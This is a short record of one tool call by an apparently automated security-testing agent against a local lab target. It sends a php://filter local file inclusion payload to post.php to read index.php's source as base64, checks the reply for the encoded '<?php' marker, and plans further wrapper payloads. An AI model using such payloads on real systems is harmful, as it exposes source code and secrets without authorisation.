# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试php://filter读取index.php源码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含Base64编码字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"PD9waHA","method":"GET","query-params":"id=php://filter/read=convert.base64-encode/resource=index.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"human_readable_thought":"测试php://filter读取index.php源码","identifier":"post_php_filter_index","next_movements":[{"content":"执行/post.php?id=参数5个伪协议载荷测试","id":"post_php_wrapper_test","op":"add"}]}
```

